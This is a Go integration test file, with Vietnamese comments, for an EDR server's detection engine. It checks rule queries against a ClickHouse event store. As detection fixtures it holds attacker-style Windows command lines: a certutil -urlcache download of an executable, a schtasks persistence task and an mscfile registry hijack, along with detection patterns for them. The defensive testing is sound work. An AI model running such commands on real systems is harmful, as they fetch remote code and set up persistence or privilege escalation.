package integration

import (
	"cmp"
	"context"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/stretchr/testify/require"

	am "github.com/duongbui234/edr-server-go/gen/edr/internalapi/agentmanagement/v1"
	uplinkv1 "github.com/duongbui234/edr-server-go/gen/edr/lab/uplink/v1"
	"github.com/duongbui234/edr-server-go/internal/contract/alertcontract"
	"github.com/duongbui234/edr-server-go/internal/contract/eventstorecontract"
	"github.com/duongbui234/edr-server-go/internal/detectionengine"
	"github.com/duongbui234/edr-server-go/internal/eventread"
	"github.com/duongbui234/edr-server-go/internal/pipe"
)

// scanLab là một kho thật cùng đường đọc của Detection engine. Dòng được ghi thẳng
// vào bảng lịch sử với giờ ghi kho chọn trước, để test đặt được sự kiện vào đúng lát.
type scanLab struct {
	*eventStore
	reader *eventread.Store
	start  time.Time // Đầu lát mặc định, cách hiện tại một giờ.
	agent  string    // Bản cài mặc định.
	group  string    // Nhóm mặc định.
	seq    int64     // record_seq kế tiếp, mỗi dòng một số nên một ID.
}

// newScanLab dựng một kho riêng cho test.
func newScanLab(t *testing.T) *scanLab {
	t.Helper()
	store := startEventStore(t, eventStoreOptions{})
	endpoint, err := url.Parse(store.httpURL)
	require.NoError(t, err)
	return &scanLab{
		eventStore: store,
		reader:     eventread.NewStore(*endpoint, eventstorecontract.DetectionUser, store.detectionPassword, http.DefaultClient, 5*time.Second),
		start:      time.Now().UTC().Truncate(time.Second).Add(-time.Hour),
		agent:      uuid.NewString(), group: uuid.NewString(),
	}
}

// scanRow là một dòng của bảng events kèm ba cột mà materialized view thường đặt.
type scanRow struct {
	eventStoreRow
	IngestTime string `json:"ingest_time"`
	AttemptID  string `json:"ingest_attempt_id"`
	ExpiresAt  string `json:"expires_at"`
}

// event dựng một sự kiện ghi kho đúng đầu lát mặc định. fields là phần JSON OCSF
// riêng của sự kiện; các cột chép giá trị từ đó như Event sink làm. edit sửa dòng
// trước khi trả, có thể nil.
func (l *scanLab) event(t *testing.T, class, activity int, fields map[string]any, edit func(*scanRow)) scanRow {
	t.Helper()
	l.seq++
	raw, err := json.Marshal(fields)
	require.NoError(t, err)
	row := scanRow{
		eventStoreRow: testStoreRow(l.agent, l.group, 1, l.seq, l.start),
		IngestTime:    formatStoreTime(l.start), AttemptID: uuid.NewString(),
		ExpiresAt: formatStoreTime(l.start.Add(7 * 24 * time.Hour)),
	}
	row.ClassUID, row.ActivityID, row.Raw, row.UserName, row.SrcIP = uint32(class), uint16(activity), string(raw), nil, nil
	if user, ok := fields["user"].(map[string]any); ok {
		name := user["name"].(string)
		row.UserName = &name
	}
	if src, ok := fields["src_endpoint"].(map[string]any); ok {
		ip := src["ip"].(string)
		if !strings.Contains(ip, ":") {
			ip = "::ffff:" + ip // Kho lưu IPv4 ở dạng này.
		}
		row.SrcIP = &ip
	}
	if edit != nil {
		edit(&row)
	}
	return row
}

// process dựng sự kiện chạy tiến trình với dòng lệnh cho trước.
func (l *scanLab) process(t *testing.T, cmdLine string, edit func(*scanRow)) scanRow {
	t.Helper()
	return l.event(t, 1007, 1, map[string]any{"process": map[string]any{"cmd_line": cmdLine}}, edit)
}

// put ghi các dòng trong một INSERT.
func (l *scanLab) put(t *testing.T, rows ...scanRow) {
	t.Helper()
	var body strings.Builder
	body.WriteString("INSERT INTO edr.events FORMAT JSONEachRow\n")
	for _, row := range rows {
		line, err := json.Marshal(row)
		require.NoError(t, err)
		body.Write(line)
		body.WriteByte('\n')
	}
	l.queryAsAdmin(t, body.String())
}

// second là lát một giây bắt đầu sau đầu lát mặc định n giây.
func (l *scanLab) second(n int) eventread.Slice {
	from := l.start.Add(time.Duration(n) * time.Second)
	return eventread.Slice{From: from, To: from.Add(time.Second), Until: from.Add(time.Second)}
}

// scan chạy các truy vấn trên lát với phạm vi chặn cho trước.
func (l *scanLab) scan(t *testing.T, holds *am.GetUplinkHoldsResponse, slice eventread.Slice, limit int, programs ...pipe.Program) eventread.Result {
	t.Helper()
	now := time.Now()
	held, err := eventread.NewHolds(holds, now)
	require.NoError(t, err)
	view, err := eventread.Open(l.reader, held, eventread.Scope{All: true}, now)
	require.NoError(t, err)
	result, err := view.Scan(t.Context(), programs, slice, limit)
	require.NoError(t, err)
	return result
}

// noHolds là phản hồi "không chặn gì" của Agent Management.
func noHolds() *am.GetUplinkHoldsResponse { return &am.GetUplinkHoldsResponse{Complete: true} }

// program dịch một truy vấn hợp lệ.
func program(t *testing.T, query string, entity ...string) pipe.Program {
	t.Helper()
	q, err := pipe.Parse(query)
	require.NoError(t, err, query)
	p, err := pipe.Compile(q, entity, 0)
	require.NoError(t, err)
	return p
}

// matched trả event_id khớp từng truy vấn, đã sắp.
func matched(result eventread.Result, programs int) [][]string {
	out := make([][]string, programs)
	for _, m := range result.Matches {
		out[m.Program] = append(out[m.Program], m.EventID.String())
	}
	for i := range out {
		slices.Sort(out[i])
	}
	return out
}

// eventIDs trả ID của các dòng, đã sắp; nil khi không có dòng nào.
func eventIDs(rows ...scanRow) []string {
	var out []string
	for _, r := range rows {
		out = append(out, r.EventID)
	}
	slices.Sort(out)
	return out
}

// Ba luật mẫu của lab bắt đúng kịch bản của mình (LLD 06.16 mục 3.4) và không bắt
// lệnh gần giống. Luật mscfile chỉ thấy khoá được ghi bằng dòng lệnh: Agent không thu
// registry, và mô tả luật phải nói điều đó cho người trực.
func TestSampleRulesMatchTheirScenarios(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	certutil := lab.process(t, `certutil.exe -urlcache -split -f http://192.0.2.7/a.exe`, nil)
	schtasks := lab.process(t, `SCHTASKS.EXE /Create /tn Updater /tr C:\Users\Public\a.exe /sc minute`, nil)
	query := lab.process(t, `schtasks /query /fo LIST`, nil)
	mscfile := lab.process(t, `reg add HKCU\Software\Classes\mscfile\shell\open\command /d C:\a.exe /f`, nil)
	msc := lab.process(t, `mmc.exe C:\Windows\System32\eventvwr.msc`, nil)
	lab.put(t, certutil, schtasks, query, mscfile, msc)

	rules := detectionengine.SampleRules()
	require.Len(t, rules, 3)
	var programs []pipe.Program
	for _, r := range rules {
		programs = append(programs, program(t, r.Query, r.EntityFields...))
	}
	got := matched(lab.scan(t, noHolds(), lab.second(0), 100, programs...), len(programs))
	require.Equal(t, [][]string{eventIDs(certutil), eventIDs(schtasks), eventIDs(mscfile)}, got)
	require.Contains(t, rules[2].Description, "Chỉ bắt được một phần", "giới hạn phải ghi ngay trong mô tả luật")
}

// Mỗi truy vấn khớp đúng những sự kiện mà người viết luật mong đợi. Các truy vấn
// chạy chung một lô như thật, rồi từng câu chạy riêng, vì luật đi một mình được dịch
// thành câu SQL khác (LLD 06.16 mục 4.4) và phải cho cùng kết quả.
func TestScanMatchesWhatTheRuleSays(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	certutil := lab.process(t, `CertUtil.exe -urlcache -f http://192.0.2.7/a.exe`, nil)
	slash := lab.process(t, `certutil /urlcache`, nil)
	split := lab.process(t, "certutil\n-f\nurlcache", nil) // Xuống dòng trong dòng lệnh không giấu được lệnh.
	other := lab.process(t, `notepad.exe 100%_done\n 'a' "b"`, nil)
	plain := lab.process(t, `notepad.exe 100xxdone\n 'a' "b"`, nil)
	unicode := lab.process(t, `C:\Người Dùng\ĐỘC.exe`, nil)
	noCommand := lab.event(t, 1007, 1, map[string]any{"process": map[string]any{"pid": 7, "name": "a.exe"}}, nil)
	login := lab.event(t, 3002, 1, map[string]any{"user": map[string]any{"name": "Admin"}, "src_endpoint": map[string]any{"ip": "192.0.2.10"}}, nil)
	login6 := lab.event(t, 3002, 1, map[string]any{"user": map[string]any{"name": "an"}, "src_endpoint": map[string]any{"ip": "2001:db8::5"}}, nil)
	outbound := lab.event(t, 4001, 1, map[string]any{"src_endpoint": map[string]any{"ip": "10.0.0.5"},
		"dst_endpoint": map[string]any{"ip": "198.51.100.9", "port": 443}}, func(r *scanRow) { r.Stream = 2 })
	all := []scanRow{certutil, slash, split, other, plain, unicode, noCommand, login, login6, outbound}
	lab.put(t, all...)

	tests := []struct {
		query string
		want  []scanRow
	}{
		{`class_uid=1007 activity_id=1 process.cmd_line="*certutil*" process.cmd_line="*urlcache*"`, []scanRow{certutil, slash, split}},
		{`process.cmd_line="certutil /urlcache"`, []scanRow{slash}},
		{`process.cmd_line="CERTUTIL*"`, []scanRow{certutil, slash, split}},
		{`process.cmd_line="certutil"`, nil}, // Không có dấu * thì so cả chuỗi.
		// Ký tự riêng của LIKE, của SQL và của giao thức HTTP khớp đúng nghĩa đen.
		{`process.cmd_line="*100%_done\n 'a' ""b"""`, []scanRow{other}},
		{`process.cmd_line="*done\n*"`, []scanRow{other, plain}},
		{"process.cmd_line=\"certutil\n*\"", []scanRow{split}},
		{`process.cmd_line="*người dùng\độc*"`, []scanRow{unicode}},
		// Trường vắng mặt không khớp phép nào, kể cả !=. NOT thì ngược lại.
		{`process.cmd_line!="*certutil*"`, []scanRow{other, plain, unicode}},
		{`class_uid=1007 NOT process.cmd_line="*certutil*"`, []scanRow{other, plain, unicode, noCommand}},
		{`process.cmd_line="*"`, []scanRow{certutil, slash, split, other, plain, unicode}},
		{`user.name IN (admin, "a?")`, []scanRow{login}},
		{`src_endpoint.ip=192.0.2.0/24`, []scanRow{login}},
		{`src_endpoint.ip=192.0.2.10`, []scanRow{login}},
		{`src_endpoint.ip!=192.0.2.10`, []scanRow{login6, outbound}},
		{`src_endpoint.ip="2001:db8::/32"`, []scanRow{login6}},
		{`src_endpoint.ip=0.0.0.0/0`, []scanRow{login, outbound}},
		{`dst_endpoint.ip IN (203.0.113.1, 198.51.100.0/24)`, []scanRow{outbound}},
		{`dst_endpoint.port>=443 dst_endpoint.port<444`, []scanRow{outbound}},
		{`dst_endpoint.port!=80`, []scanRow{outbound}},
		{`edr.stream=ALERT`, []scanRow{outbound}},
		{`edr.agent_id=` + lab.agent, all},
		{`device.hostname=kt-05 class_uid=3002`, []scanRow{login, login6}},
		// NOT chặt hơn AND, AND chặt hơn OR.
		{`class_uid=4001 OR class_uid=3002 user.name=an`, []scanRow{outbound, login6}},
		{`(class_uid=4001 OR class_uid=3002) NOT user.name=an`, []scanRow{outbound, login}},
	}
	programs, want := make([]pipe.Program, len(tests)), make([][]string, len(tests))
	for i, tt := range tests {
		programs[i], want[i] = program(t, tt.query), eventIDs(tt.want...)
	}
	together := matched(lab.scan(t, noHolds(), lab.second(0), 100, programs...), len(programs))
	for i, tt := range tests {
		require.Equal(t, want[i], together[i], "chung lô: %s", tt.query)
		alone := matched(lab.scan(t, noHolds(), lab.second(0), 100, programs[i]), 1)
		require.Equal(t, want[i], alone[0], "chạy riêng: %s", tt.query)
	}
	// Mọi trường trong danh mục chạy được trên kho, không câu nào sai kiểu.
	for _, name := range pipe.Fields() {
		value := "1"
		if strings.HasSuffix(name, ".ip") {
			value = "192.0.2.1" // Trường địa chỉ không nhận giá trị khác địa chỉ.
		}
		lab.scan(t, noHolds(), lab.second(0), 100, program(t, name+`!=`+value, name), program(t, `class_uid=1 OR `+name+` IN (`+value+`, `+value+`)`))
	}
}

// Kết quả mang đủ những gì cảnh báo cần: ai, lúc nào, thực thể, mức độ, kết quả xử
// lý tại máy và các đối tượng để SOC đem đi tìm.
func TestScanReturnsWhatAnAlertNeeds(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	const sha256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
	file := map[string]any{"name": "a.exe", "path": `C:\Users\nva\a.exe`, "hashes": []any{
		map[string]any{"algorithm_id": 1, "value": "44d88612fea8a8f36de82e1278abb02f"}, map[string]any{"algorithm_id": 3, "value": sha256}}}
	user := map[string]any{"name": `KT05\An`}
	observable := func(name string, kind alertcontract.ObservableType, value string) alertcontract.Observable {
		return alertcontract.Observable{Name: name, Type: kind, Value: value}
	}
	files := []alertcontract.Observable{
		observable("file.name", alertcontract.ObservableFileName, "a.exe"),
		observable("file.path", alertcontract.ObservableOther, `C:\Users\nva\a.exe`),
		observable("file.hash.sha256", alertcontract.ObservableHash, sha256),
	}
	account := observable("user.name", alertcontract.ObservableUser, `KT05\An`)
	source := observable("src_endpoint.ip", alertcontract.ObservableIP, "192.0.2.10")

	for _, tt := range []struct {
		name   string
		class  int
		fields map[string]any
		entity []string // Trường thực thể của luật.
		want   string   // Thực thể.
		seen   []alertcontract.Observable
	}{
		{"tiến trình", 1007, map[string]any{"process": map[string]any{"file": file, "user": user}}, nil, "", append(slices.Clone(files), account)},
		{"nạp DLL", 1005, map[string]any{"module": map[string]any{"file": file}}, []string{"module.file.path"}, `c:\users\nva\a.exe`, files},
		{"tạo tệp", 1001, map[string]any{"file": file}, []string{"file.name"}, "a.exe", files},
		{"tác vụ hẹn giờ", 1006, map[string]any{"job": map[string]any{"file": file, "user": user}}, []string{"job.user.name"}, `kt05\an`, append(slices.Clone(files), account)},
		{"dịch vụ Windows", 201004, map[string]any{"win_service": map[string]any{"name": "x", "service_start_name": `KT05\An`}}, []string{"win_service.name"}, "x", []alertcontract.Observable{account}},
		{"đăng nhập", 3002, map[string]any{"user": user, "src_endpoint": map[string]any{"ip": "192.0.2.10"}}, []string{"src_endpoint.ip"}, "192.0.2.10", []alertcontract.Observable{account, source}},
		{"kết nối", 4001, map[string]any{"src_endpoint": map[string]any{"ip": "192.0.2.10"}, "dst_endpoint": map[string]any{"ip": "2001:db8::9", "port": 443}},
			[]string{"dst_endpoint.ip", "dst_endpoint.port"}, `["2001:db8::9","443"]`,
			[]alertcontract.Observable{source, observable("dst_endpoint.ip", alertcontract.ObservableIP, "2001:db8::9")}},
		{"cảnh báo tại máy", 2004, map[string]any{"disposition_id": 3, "finding_info": map[string]any{"types": []any{"<EICAR>"}}, "evidences": []any{map[string]any{"file": file}}},
			[]string{"finding_info.types", "process.name"}, `["<eicar>",""]`, files},
	} {
		t.Run(tt.name, func(t *testing.T) {
			row := lab.event(t, tt.class, 1, tt.fields, func(r *scanRow) { r.SeverityID = 4 })
			lab.put(t, row)
			result := lab.scan(t, noHolds(), lab.second(0), 100, program(t, "class_uid="+fmt.Sprint(tt.class), tt.entity...))
			require.Len(t, result.Matches, 1)
			require.Empty(t, result.TooMany)
			got := result.Matches[0]
			id, err := hex.DecodeString(row.EventID)
			require.NoError(t, err)
			disposition, _ := tt.fields["disposition_id"].(int)
			require.Equal(t, eventread.Match{
				EventID: alertcontract.EventID(id), AgentID: uuid.MustParse(lab.agent), GroupID: uuid.MustParse(lab.group), Hostname: "KT-05",
				Time: lab.start.Add(-time.Minute), ExpiresAt: lab.start.Add(7 * 24 * time.Hour),
				Entity:   cmp.Or(tt.want, lab.agent), // Luật không khai trường nào thì thực thể là bản cài.
				Severity: 4, Disposition: disposition, Observables: tt.seen,
			}, got)
		})
	}
}

// Hợp đồng đọc của 06.4 mục 5 áp cho luật: mỗi sự kiện xét đúng một lần, bằng nội
// dung của lần ghi đầu, và dữ liệu đang bị chặn hay hết hạn không sinh cảnh báo.
func TestScanFollowsTheReadContract(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	bad := program(t, `process.cmd_line="*bad*"`)
	fine := program(t, `process.cmd_line="*fine*"`)
	both := func(t *testing.T, holds *am.GetUplinkHoldsResponse, slice eventread.Slice) [][]string {
		t.Helper()
		together := matched(lab.scan(t, holds, slice, 100, bad, fine), 2)
		alone := [][]string{matched(lab.scan(t, holds, slice, 100, bad), 1)[0], matched(lab.scan(t, holds, slice, 100, fine), 1)[0]}
		require.Equal(t, together, alone, "chạy chung và chạy riêng phải cho cùng kết quả")
		return together
	}
	at := func(d time.Duration) string { return formatStoreTime(lab.start.Add(d)) }

	// again là bản sao vật lý của một dòng, ghi kho muộn hơn.
	again := func(row scanRow, ingest time.Duration, edit func(*scanRow)) scanRow {
		row.IngestTime, row.AttemptID = at(ingest), uuid.NewString()
		if edit != nil {
			edit(&row)
		}
		return row
	}
	once := lab.process(t, "bad once", nil)
	moved := lab.process(t, "bad moved", nil)
	rewritten := lab.process(t, "fine first", nil)
	edge := lab.process(t, "bad edge", func(r *scanRow) { r.IngestTime = at(time.Second) }) // Đúng cuối lát 0, nên thuộc lát 1.
	late := lab.process(t, "bad late", func(r *scanRow) {
		// Agent gửi bù: phát sinh từ hai ngày trước, vừa mới vào kho.
		r.IngestTime, r.Time, r.ReceivedAt = at(5*time.Second), at(-48*time.Hour), at(5*time.Second)
	})
	expired := lab.process(t, "bad expired", func(r *scanRow) {
		r.IngestTime, r.ExpiresAt = at(5*time.Second), formatStoreTime(time.Now().Add(2*time.Second))
	})
	lab.put(t, once, moved, rewritten, edge, late, expired,
		again(once, 0, nil), again(once, 3*time.Second, nil),
		again(moved, 3*time.Second, func(r *scanRow) { r.GroupID = uuid.NewString() }), // Máy đổi nhóm giữa hai lần ghi.
		again(rewritten, 3*time.Second, func(r *scanRow) { r.Raw = `{"process":{"cmd_line":"bad second"}}` }))

	require.Equal(t, [][]string{eventIDs(once, moved), eventIDs(rewritten)}, both(t, noHolds(), lab.second(0)))
	require.Equal(t, [][]string{eventIDs(edge), nil}, both(t, noHolds(), lab.second(1)))
	require.Equal(t, [][]string{nil, nil}, both(t, noHolds(), lab.second(3)), "bản sao ở lát sau không phải sự kiện mới")
	require.Equal(t, [][]string{eventIDs(late), nil}, both(t, noHolds(), lab.second(5)), "gửi bù vẫn được xét, hết hạn thì không")

	hold := func(epoch []byte, first, last int64) *am.GetUplinkHoldsResponse {
		return &am.GetUplinkHoldsResponse{Complete: true, Holds: []*am.UplinkHold{{
			AgentId: lab.agent, Stream: uplinkv1.Stream_STREAM_TELEMETRY, QueueEpoch: epoch, FirstSeq: first, LastSeq: last}}}
	}
	epoch, err := hex.DecodeString(once.QueueEpoch)
	require.NoError(t, err)
	other := slices.Clone(epoch)
	other[0]++
	require.Equal(t, [][]string{eventIDs(moved), eventIDs(rewritten)}, both(t, hold(epoch, once.RecordSeq, once.RecordSeq), lab.second(0)))
	require.Equal(t, [][]string{nil, nil}, both(t, hold(nil, 1, 100), lab.second(0)), "không ghi epoch là chặn mọi epoch")
	require.Equal(t, [][]string{eventIDs(once, moved), eventIDs(rewritten)}, both(t, hold(other, 1, 100), lab.second(0)))

	// Quét bù sau gỡ chặn chỉ xét phần vừa gỡ.
	released, err := eventread.NewHolds(hold(epoch, moved.RecordSeq, moved.RecordSeq), time.Now())
	require.NoError(t, err)
	slice := lab.second(0)
	slice.Only = released
	require.Equal(t, [][]string{eventIDs(moved), nil}, both(t, noHolds(), slice))
}

// Một luật quá rộng không được làm mất kết quả của luật khác, và kết quả bị cắt
// không bao giờ trông như đủ.
func TestScanReportsRulesThatMatchTooMuch(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	var rows []scanRow
	for i := range 12 {
		rows = append(rows, lab.process(t, fmt.Sprintf("noise %d", i), func(r *scanRow) {
			if i >= 9 { // Ba sự kiện từ một bản cài khác.
				r.AgentID = "00000000-0000-4000-8000-000000000001"
			}
		}))
	}
	rare := lab.process(t, "rare", nil)
	lab.put(t, append(rows, rare)...)
	noise, quiet := program(t, `process.cmd_line="noise*"`), program(t, `process.cmd_line=rare`)

	exact := lab.scan(t, noHolds(), lab.second(0), 12, noise, quiet)
	require.Empty(t, exact.TooMany, "đúng trần chưa phải là vượt")
	require.Equal(t, [][]string{eventIDs(rows...), eventIDs(rare)}, matched(exact, 2))
	require.Positive(t, exact.Took)

	over := lab.scan(t, noHolds(), lab.second(0), 11, noise, quiet)
	require.Equal(t, []int{0}, over.TooMany)
	require.Equal(t, [][]string{nil, eventIDs(rare)}, matched(over, 2), "kết quả bị cắt của luật vượt trần không được trả")

	// Đọc gọn: tối đa 5 sự kiện mỗi thực thể, nên thực thể nào cũng còn mặt.
	slice := lab.second(0)
	slice.Compact = true
	compact := lab.scan(t, noHolds(), slice, 11, noise, quiet)
	require.Empty(t, compact.TooMany)
	agents := make(map[string]int)
	for _, m := range compact.Matches {
		if m.Program == 0 {
			agents[m.Entity]++
		}
	}
	require.Equal(t, map[string]int{lab.agent: 5, "00000000-0000-4000-8000-000000000001": 3}, agents)

	// Đọc gọn là đường cuối: vượt trần thì vẫn trả M kết quả, chia đều cho các thực thể,
	// không báo "khớp quá nhiều". Báo thế thì luật không có cảnh báo nào (Q15).
	capped := lab.scan(t, noHolds(), slice, 7, noise, quiet)
	require.Empty(t, capped.TooMany)
	clear(agents)
	for _, m := range capped.Matches {
		if m.Program == 0 {
			agents[m.Entity]++
		}
	}
	require.Equal(t, map[string]int{lab.agent: 4, "00000000-0000-4000-8000-000000000001": 3}, agents, "mỗi vòng mỗi thực thể thêm một sự kiện")

	empty := lab.second(0)
	empty.To = empty.From
	require.Empty(t, lab.scan(t, noHolds(), empty, 11, noise).Matches, "lát rỗng không đọc kho")
}

// Đọc gọn giữ năm sự kiện phát sinh mới nhất của mỗi thực thể (LLD 06.16 mục 4.2),
// như câu đếm: cảnh báo đang bị dò dồn dập lấy "giờ cuối" từ đó. Lấy năm sự kiện bất
// kỳ thì giờ cuối là một lúc ngẫu nhiên giữa cuộc tấn công.
func TestScanCompactKeepsTheNewestEventsOfEachEntity(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	var rows []scanRow
	for i := range 40 {
		rows = append(rows, lab.process(t, "noise", func(r *scanRow) { r.Time = formatStoreTime(lab.start.Add(time.Duration(i) * time.Second)) }))
	}
	lab.put(t, rows...)

	slice := lab.second(0)
	slice.Compact = true
	compact := lab.scan(t, noHolds(), slice, 100, program(t, `process.cmd_line=noise`))
	require.Equal(t, eventIDs(rows[35:]...), matched(compact, 1)[0])
}

// Luật quá rộng khớp hàng nghìn sự kiện có đường dẫn dài. Gửi hết phần đó về thì
// phản hồi vượt 4 MiB, cả lát bị coi là quá nặng và mọi luật cùng lô đứng lại theo.
func TestScanKeepsOtherRulesWhenOneFloods(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	lab.queryAsAdmin(t, fmt.Sprintf(`INSERT INTO edr.events (event_id, agent_id, group_id, stream, record_seq, queue_epoch, time, received_at, class_uid, raw, ingest_time, expires_at)
		SELECT lower(hex(SHA256(toString(number)))), '%s', '%s', 'TELEMETRY', number, '%s', '%s', '%[4]s', 1007,
		  '{"process":{"cmd_line":"noise","file":{"name":"' || repeat('n', 500) || '","path":"' || repeat('p', 500) || '"}}}', '%[4]s', '%[5]s' FROM numbers(6000)`,
		lab.agent, lab.group, strings.Repeat("0", 32), formatStoreTime(lab.start), formatStoreTime(lab.start.Add(24*time.Hour))))
	rare := lab.process(t, "rare", nil)
	lab.put(t, rare)

	result := lab.scan(t, noHolds(), lab.second(0), 5000, program(t, `process.cmd_line=noise`), program(t, `process.cmd_line=rare`))
	require.Equal(t, []int{0}, result.TooMany)
	require.Equal(t, [][]string{nil, eventIDs(rare)}, matched(result, 2))
}

// Đợt dò từ rất nhiều nguồn khớp nhiều thực thể hơn mức một phản hồi chứa nổi. Đọc
// gọn vẫn phải trả kết quả: mỗi thực thể trong phần giữ lại có một sự kiện, và phản
// hồi không vượt 4 MiB. Trả lỗi "quá nặng" ở đây thì không còn cách đọc nào khác.
func TestScanCompactStaysWithinTheResponseLimit(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	const agents = 4000 // Mỗi dòng kết quả khoảng 1,5 KB, nên 4000 thực thể là quá 4 MiB.
	lab.queryAsAdmin(t, fmt.Sprintf(`INSERT INTO edr.events (event_id, agent_id, group_id, stream, record_seq, queue_epoch, time, received_at, class_uid, raw, ingest_time, expires_at)
		SELECT lower(hex(SHA256(toString(number)))), toUUID(concat('00000000-0000-4000-8000-', leftPad(hex(number), 12, '0'))), '%s', 'TELEMETRY', number, '%s', '%s', '%[3]s', 1007,
		  '{"process":{"cmd_line":"noise","file":{"name":"' || repeat('n', 500) || '","path":"' || repeat('p', 500) || '"}}}', '%[3]s', '%[4]s' FROM numbers(%[5]d)`,
		lab.group, strings.Repeat("0", 32), formatStoreTime(lab.start), formatStoreTime(lab.start.Add(24*time.Hour)), agents))

	slice := lab.second(0)
	slice.Compact = true
	result := lab.scan(t, noHolds(), slice, 5000, program(t, `process.cmd_line=noise`))
	require.Empty(t, result.TooMany)
	entities := map[string]bool{}
	for _, m := range result.Matches {
		entities[m.Entity] = true
	}
	require.Len(t, entities, len(result.Matches), "chưa thực thể nào được hai sự kiện khi còn thực thể chưa được một")
	require.Greater(t, len(entities), 1000, "phần giữ lại phải đủ lớn để còn dùng được")
}

// Vòng chạy xử lý khác nhau cho lát quá nặng, luật hỏng và kho hỏng (LLD 06.16 mục
// 6.3), nên Scan phải phân biệt đúng trên lỗi thật của ClickHouse.
func TestScanTellsHeavySlicesFromStoreFaults(t *testing.T) {
	t.Parallel()
	lab := newScanLab(t)
	lab.queryAsAdmin(t, fmt.Sprintf(`INSERT INTO edr.events (event_id, agent_id, group_id, stream, record_seq, queue_epoch, time, received_at, class_uid, raw, ingest_time, expires_at)
		SELECT lower(hex(SHA256(toString(number)))), '%s', '%s', 'TELEMETRY', number, '%s', '%s', '%s', 1007,
		  '{"process":{"cmd_line":"' || repeat('x', 4000) || '"}}', '%[5]s', '%[6]s' FROM numbers(200000)`,
		lab.agent, lab.group, strings.Repeat("0", 32), formatStoreTime(lab.start), formatStoreTime(lab.start), formatStoreTime(lab.start.Add(24*time.Hour))))
	scan := func(ctx context.Context, limit int, password string) error {
		endpoint, err := url.Parse(lab.httpURL)
		require.NoError(t, err)
		reader := eventread.NewStore(*endpoint, eventstorecontract.DetectionUser, password, http.DefaultClient, 5*time.Second)
		held, err := eventread.NewHolds(noHolds(), time.Now())
		require.NoError(t, err)
		view, err := eventread.Open(reader, held, eventread.Scope{All: true}, time.Now())
		require.NoError(t, err)
		_, err = view.Scan(ctx, []pipe.Program{program(t, "class_uid=1007"), program(t, "class_uid=1")}, lab.second(0), limit)
		return err
	}
	// 200.000 sự kiện 4 KB: chọn lần ghi đầu cần hơn 512 MiB của tài khoản.
	require.ErrorIs(t, scan(t.Context(), 100, lab.detectionPassword), eventread.ErrTooHeavy)

	err := scan(t.Context(), 100, "sai-mat-khau")
	require.Error(t, err)
	require.NotErrorIs(t, err, eventread.ErrTooHeavy)
	var fault *eventread.ProgramError
	require.NotErrorAs(t, err, &fault, "sai mật khẩu là lỗi hạ tầng, không phải lỗi của luật")
	stopped, cancel := context.WithCancel(t.Context())
	cancel()
	require.ErrorIs(t, scan(stopped, 100, lab.detectionPassword), context.Canceled)
}
